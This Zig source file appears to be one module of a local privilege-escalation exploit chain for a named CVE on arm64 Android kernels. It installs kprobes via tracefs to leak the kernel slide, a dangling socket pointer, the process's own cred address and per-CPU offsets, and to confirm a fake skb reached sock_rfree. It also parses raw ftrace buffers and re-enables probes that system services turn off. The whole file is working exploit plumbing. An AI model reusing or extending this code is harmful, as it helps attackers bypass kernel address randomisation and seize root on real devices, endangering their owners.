//! tracefs plumbing for the CVE-2026-143466 chain.
//!
//! Probes installed (group is `o3pe` when it can be enabled, otherwise the
//! proven `irq` group):
//!
//!   p:<g>/u6  inet6_cleanup_sock np=+0x358($arg1):u64 mk=+0x68(+0x358($arg1)):u64
//!   r:<g>/pcr prepare_creds ret=$retval:u64
//!   p:<g>/pco __arm64_sys_getuid o0..o3=@__per_cpu_offset[0..3]
//!   p:<g>/sr  sock_rfree skb=$arg1:u64 sk=+0x18($arg1):u64 ts=+0xe8($arg1):u32
//!
//! `u6` gives us both the slide (raw record `ip` = probe address = symbol +
//! slide) and the dangling `pinet6` pointer + payload marker; `pcr` gives our
//! own cred; `pco` gives `__per_cpu_offset[cpu]`; `sr` confirms that our fake
//! skb actually reached sock_rfree.
//!
//! Records are parsed from `per_cpu/cpuN/trace_pipe_raw` in binary ftrace
//! page format (no text parsing, no kmsg, no oops).

const std = @import("std");
const sys = @import("sys.zig");
const log = @import("log.zig");
const util = @import("util.zig");
const target = @import("target.zig");

pub const TR = "/sys/kernel/tracing";

pub const CPU_MAX: usize = 4;

pub const U6Rec = struct { cpu: u8, pid: i32, ip: u64, np: u64, mk: u64 };
pub const PcrRec = struct { cpu: u8, pid: i32, ret: u64 };
pub const PcoRec = struct { cpu: u8, pid: i32, o: [CPU_MAX]u64 };
pub const SrRec = struct { cpu: u8, pid: i32, skb: u64, sk: u64, ts: u32 };

pub const Drain = struct {
    u6: [128]U6Rec = undefined,
    u6_n: usize = 0,
    pcr: [64]PcrRec = undefined,
    pcr_n: usize = 0,
    pco: [32]PcoRec = undefined,
    pco_n: usize = 0,
    sr: [256]SrRec = undefined,
    sr_n: usize = 0,

    pub fn reset(self: *Drain) void {
        self.u6_n = 0;
        self.pcr_n = 0;
        self.pco_n = 0;
        self.sr_n = 0;
    }
};

var g_grp: [8]u8 = undefined;
var g_grp_len: usize = 0;
var g_id_u6: u16 = 0;
var g_id_pcr: u16 = 0;
var g_id_pco: u16 = 0;
var g_id_sr: u16 = 0;
var g_raw: [(1 << 18) + 4096]u8 = undefined;

pub fn group() []const u8 {
    return g_grp[0..g_grp_len];
}

fn readU16(b: []const u8, off: usize) u16 {
    return std.mem.readInt(u16, b[off..][0..2], .little);
}
fn readU32(b: []const u8, off: usize) u32 {
    return std.mem.readInt(u32, b[off..][0..4], .little);
}
fn readU64(b: []const u8, off: usize) u64 {
    return std.mem.readInt(u64, b[off..][0..8], .little);
}

// ---------------------------------------------------------------------------
// setup
// ---------------------------------------------------------------------------

fn removeProbes(grp: []const u8) void {
    // Best-effort cleanup: removing a probe that was never installed is an
    // expected failure, and cleanup must still try every probe name.  Disable
    // the group and each event first, otherwise deleting an enabled probe
    // returns -EBUSY and stale probes keep firing into the ring buffer.
    var gbuf: [96]u8 = undefined;
    if (util.bufPrintZ(&gbuf, TR ++ "/events/{s}/enable", .{grp})) |gp| {
        util.writeFile(gp, "0") catch {};
    } else |_| {}
    const kp = TR ++ "/kprobe_events";
    for ([_][]const u8{ "u6", "pcr", "pco", "sr" }) |e| {
        var ebuf: [128]u8 = undefined;
        if (util.bufPrintZ(&ebuf, TR ++ "/events/{s}/{s}/enable", .{ grp, e })) |ep| {
            util.writeFile(ep, "0") catch {};
        } else |_| {}
        var buf: [64]u8 = undefined;
        const z = util.bufPrintZ(&buf, "-:{s}/{s}\n", .{ grp, e }) catch continue;
        util.writeAppend(kp, z) catch {};
    }
}

fn addProbes(grp: []const u8) !void {
    const kp = TR ++ "/kprobe_events";
    var b: [512]u8 = undefined;
    const defs = .{
        "p:{s}/u6 inet6_cleanup_sock np=+0x358($arg1):u64 mk=+0x68(+0x358($arg1)):u64\n",
        "r:{s}/pcr prepare_creds ret=$retval:u64\n",
        "p:{s}/pco __arm64_sys_getuid o0=@__per_cpu_offset:u64 o1=@__per_cpu_offset+8:u64 o2=@__per_cpu_offset+16:u64 o3=@__per_cpu_offset+24:u64\n",
        "p:{s}/sr sock_rfree skb=$arg1:u64 sk=+0x18($arg1):u64 ts=+0xe8($arg1):u32\n",
    };
    inline for (defs) |d| {
        const line = try util.bufPrintZ(&b, d, .{grp});
        util.writeAppend(kp, line) catch |e| {
            log.print("[-] kprobe_events append failed ({s}): {s}", .{ @errorName(e), line });
            return e;
        };
    }
}

fn readEventId(grp: []const u8, ev: []const u8) !u16 {
    var pbuf: [128]u8 = undefined;
    const path = try util.bufPrintZ(&pbuf, TR ++ "/events/{s}/{s}/id", .{ grp, ev });
    var buf: [64]u8 = undefined;
    const n = try util.readFile(path, &buf);
    if (n == 0) return error.InvalidEventId;
    const v = util.parseU64(buf[0..n]) orelse return error.InvalidEventId;
    if (v == 0 or v > 0xffff) return error.InvalidEventId;
    return @intCast(v);
}

fn enableGroup(grp: []const u8) !void {
    // Preferred: only our events.  Try per-event enable files first; if any is
    // unavailable, fall back to the group enable file (for a fresh dynamic
    // group these contain only our four probes).
    var all_single = true;
    for ([_][]const u8{ "u6", "pcr", "pco", "sr" }) |e| {
        var pbuf: [128]u8 = undefined;
        const path = util.bufPrintZ(&pbuf, TR ++ "/events/{s}/{s}/enable", .{ grp, e }) catch {
            all_single = false;
            break;
        };
        util.writeFile(path, "1") catch {
            all_single = false;
            break;
        };
    }
    if (all_single) return;

    var pbuf: [96]u8 = undefined;
    const gpath = try util.bufPrintZ(&pbuf, TR ++ "/events/{s}/enable", .{grp});
    try util.writeFile(gpath, "1");
}

fn tryGroup(grp: []const u8) !void {
    removeProbes(grp);
    errdefer removeProbes(grp);
    try addProbes(grp);
    enableGroup(grp) catch |e| {
        log.print("[-] trace: could not enable group '{s}': {s}\n", .{ grp, @errorName(e) });
        return e;
    };
    const id_u6 = try readEventId(grp, "u6");
    const id_pcr = try readEventId(grp, "pcr");
    const id_pco = try readEventId(grp, "pco");
    const id_sr = try readEventId(grp, "sr");
    g_id_u6 = id_u6;
    g_id_pcr = id_pcr;
    g_id_pco = id_pco;
    g_id_sr = id_sr;
    @memcpy(g_grp[0..grp.len], grp);
    g_grp_len = grp.len;
}

/// Install probes, size the ring buffer, enable and switch tracing on.
pub fn setup() !void {
    util.writeFile(TR ++ "/tracing_on", "0") catch {};
    util.writeFile(TR ++ "/events/irq/enable", "0") catch {};

    tryGroup("o3pe") catch |e_o3pe| {
        log.print("[!] trace: group 'o3pe' unusable ({s}), falling back to 'irq'\n", .{@errorName(e_o3pe)});
        try tryGroup("irq");
    };

    util.writeFile(TR ++ "/buffer_size_kb", "1024") catch |e| {
        log.print("[!] trace: buffer_size_kb=1024 failed ({s}), continuing\n", .{@errorName(e)});
    };
    // Drop any backlog accumulated by the boot-time tracing setup so the
    // selftest drain sees only our fresh records.
    util.writeFile(TR ++ "/trace", "\n") catch {};
    try util.writeFile(TR ++ "/tracing_on", "1");

    // The pco probe only fires when this process issues getuid().
    _ = sys.getuid();
    log.print("[*] trace ready: group={s} ids(u6={d} pcr={d} pco={d} sr={d})\n", .{
        group(), g_id_u6, g_id_pcr, g_id_pco, g_id_sr,
    });
    diagnose();
}

/// Print the tracefs state relevant to selftest failures: current SELinux
/// context, control values and whether the per-CPU raw pipes can be opened.
/// Logging only; never fails setup.
pub fn diagnose() void {
    var buf: [256]u8 = undefined;
    if (util.readFile("/proc/self/attr/current", &buf)) |n| {
        log.print("[i] trace diag: selinux={s}\n", .{std.mem.trim(u8, buf[0..n], " \r\n")});
    } else |e| {
        log.print("[!] trace diag: selinux read failed: {s}\n", .{@errorName(e)});
    }
    if (util.readFile(TR ++ "/tracing_on", &buf)) |n| {
        log.print("[i] trace diag: tracing_on={s}", .{std.mem.trim(u8, buf[0..n], " \r\n")});
    } else |e| {
        log.print("[!] trace diag: tracing_on read failed: {s}", .{@errorName(e)});
    }
    const grp = group();
    for ([_][]const u8{ "u6", "pcr", "pco", "sr" }) |e| {
        var pb: [160]u8 = undefined;
        if (util.bufPrintZ(&pb, TR ++ "/events/{s}/{s}/enable", .{ grp, e })) |path| {
            if (util.readFile(path, &buf)) |n| {
                log.print(" {s}={s}", .{ e, std.mem.trim(u8, buf[0..n], " \r\n") });
            } else |err| {
                log.print(" {s}=err({s})", .{ e, @errorName(err) });
            }
        } else |_| {}
    }
    log.print("\n", .{});
    var cpu: usize = 0;
    while (cpu < CPU_MAX) : (cpu += 1) {
        var pb: [128]u8 = undefined;
        const path = util.bufPrintZ(&pb, TR ++ "/per_cpu/cpu{d}/trace_pipe_raw", .{cpu}) catch continue;
        if (sys.open(path, sys.O.RDONLY | sys.O.NONBLOCK | sys.O.CLOEXEC, 0)) |fd| {
            log.print("[i] trace diag: raw_cpu{d}=open\n", .{cpu});
            sys.closeFd(fd);
        } else |err| {
            log.print("[!] trace diag: raw_cpu{d} open failed: {s}\n", .{ cpu, @errorName(err) });
        }
    }
}

// ---------------------------------------------------------------------------
// raw page parsing
// ---------------------------------------------------------------------------

fn pushU6(d: *Drain, rec: U6Rec) void {
    if (d.u6_n < d.u6.len) {
        d.u6[d.u6_n] = rec;
        d.u6_n += 1;
    }
}
fn pushPcr(d: *Drain, rec: PcrRec) void {
    if (d.pcr_n < d.pcr.len) {
        d.pcr[d.pcr_n] = rec;
        d.pcr_n += 1;
    }
}
fn pushPco(d: *Drain, rec: PcoRec) void {
    if (d.pco_n < d.pco.len) {
        d.pco[d.pco_n] = rec;
        d.pco_n += 1;
    }
}
fn pushSr(d: *Drain, rec: SrRec) void {
    if (d.sr_n < d.sr.len) {
        d.sr[d.sr_n] = rec;
        d.sr_n += 1;
    }
}

fn handleRecord(rec: []const u8, cpu: u8, d: *Drain) void {
    if (rec.len < 8) return;
    const etype = readU16(rec, 0);
    const pid: i32 = @bitCast(readU32(rec, 4));
    if (etype == g_id_u6) {
        if (rec.len < 32) return;
        pushU6(d, .{
            .cpu = cpu,
            .pid = pid,
            .ip = readU64(rec, 8),
            .np = readU64(rec, 16),
            .mk = readU64(rec, 24),
        });
    } else if (etype == g_id_pcr) {
        // kretprobe head: ent(8) + func(8) + ret_ip(8), args at +24
        if (rec.len < 32) return;
        pushPcr(d, .{ .cpu = cpu, .pid = pid, .ret = readU64(rec, 24) });
    } else if (etype == g_id_pco) {
        if (rec.len < 48) return;
        pushPco(d, .{ .cpu = cpu, .pid = pid, .o = .{
            readU64(rec, 16), readU64(rec, 24), readU64(rec, 32), readU64(rec, 40),
        } });
    } else if (etype == g_id_sr) {
        if (rec.len < 36) return;
        pushSr(d, .{
            .cpu = cpu,
            .pid = pid,
            .skb = readU64(rec, 16),
            .sk = readU64(rec, 24),
            .ts = readU32(rec, 32),
        });
    }
}

pub fn parsePages(buf: []const u8, cpu: u8, d: *Drain) void {
    var base: usize = 0;
    while (base + 4096 <= buf.len) : (base += 4096) {
        const commit_u64 = readU64(buf, base + 8);
        if (commit_u64 == 0) continue;
        // ftrace commits at most one header (16 bytes) less than the page;
        // clamp before casting so corrupt/padded data cannot wrap `start+commit`.
        const commit: usize = @intCast(@min(commit_u64, 4096 - 16));
        const start = base + 16;
        const end = start + commit;
        var o: usize = start;
        while (o + 4 <= end) {
            const hdr = readU32(buf, o);
            const tl: u32 = hdr & 31;
            const td: u32 = hdr >> 5;
            var total: usize = 0;
            var data_off: usize = 0;
            if (tl == 29) { // padding
                if (td == 0) break;
                if (o + 8 > end) break;
                total = 4 + @as(usize, readU32(buf, o + 4));
            } else if (tl == 30 or tl == 31) { // time extend / timestamp
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end) break;
                total = 4 + @as(usize, readU32(buf, o + 4));
                data_off = 8;
            } else {
                total = 4 + @as(usize, tl) * 4;
                data_off = 4;
            }
            if (total < 4 or o + total > end) break;
            if (data_off != 0 and total >= data_off + 8) {
                const p = o + data_off;
                handleRecord(buf[p .. o + total], cpu, d);
            }
            o += total;
        }
    }
}

/// Test hook: override the dynamic event ids on the host.
pub fn testSetIdsForTest(id_u6: u16, id_pcr: u16, id_pco: u16, id_sr: u16) void {
    g_id_u6 = id_u6;
    g_id_pcr = id_pcr;
    g_id_pco = id_pco;
    g_id_sr = id_sr;
}

/// Best-effort re-enable of our four events and tracing_on.  System services
/// (miuibpf) periodically clear the group enable; calling this before/while
/// waiting keeps the u6/sr oracles alive.  Failures are ignored on purpose.
pub fn rearm() void {
    const grp = group();
    if (grp.len == 0) return;
    for ([_][]const u8{ "u6", "pcr", "pco", "sr" }) |e| {
        var pbuf: [128]u8 = undefined;
        const path = util.bufPrintZ(&pbuf, TR ++ "/events/{s}/{s}/enable", .{ grp, e }) catch continue;
        util.writeFile(path, "1") catch continue;
    }
    util.writeFile(TR ++ "/tracing_on", "1") catch {};
}

/// Final teardown: stop tracing, disable both possible event groups, remove
/// all four probes and shrink the ring buffer.  Leaving `tracing_on=1` with
/// `getuid`/`prepare_creds`/`sock_rfree` kprobes armed makes the kernel write
/// trace records system-wide long after the exploit has finished, which shows
/// up as idle battery drain.  Best-effort; must never fail or block cleanup.
pub fn cleanup() void {
    util.writeFile(TR ++ "/tracing_on", "0") catch {};
    // Probes live in `o3pe` normally, or `irq` when the dedicated group
    // could not be enabled; clean both so no leftovers survive.
    removeProbes("o3pe");
    removeProbes("irq");
    util.writeFile(TR ++ "/buffer_size_kb", "1") catch {};
    util.writeFile(TR ++ "/trace", "\n") catch {};
}

/// Drain all per-CPU raw trace buffers into `d` (non-blocking).
pub fn drain(d: *Drain) void {
    d.reset();
    var cpu: usize = 0;
    while (cpu < CPU_MAX) : (cpu += 1) {
        var pbuf: [96]u8 = undefined;
        const path = util.bufPrintZ(&pbuf, TR ++ "/per_cpu/cpu{d}/trace_pipe_raw", .{cpu}) catch continue;
        const fd = sys.open(path, sys.O.RDONLY | sys.O.NONBLOCK | sys.O.CLOEXEC, 0) catch continue;
        defer sys.closeFd(fd);
        var used: usize = 0;
        var rounds: usize = 0;
        while (rounds < 1024) : (rounds += 1) {
            const n = sys.read(fd, g_raw[used..]) catch break;
            if (n == 0) break;
            const total = used + n;
            const pages = total / 4096;
            if (pages > 0) {
                parsePages(g_raw[0 .. pages * 4096], @intCast(cpu), d);
                const rem = total - pages * 4096;
                if (rem > 0) std.mem.copyForwards(u8, g_raw[0..rem], g_raw[pages * 4096 .. total]);
                used = rem;
            } else {
                used = total;
            }
        }
    }
}
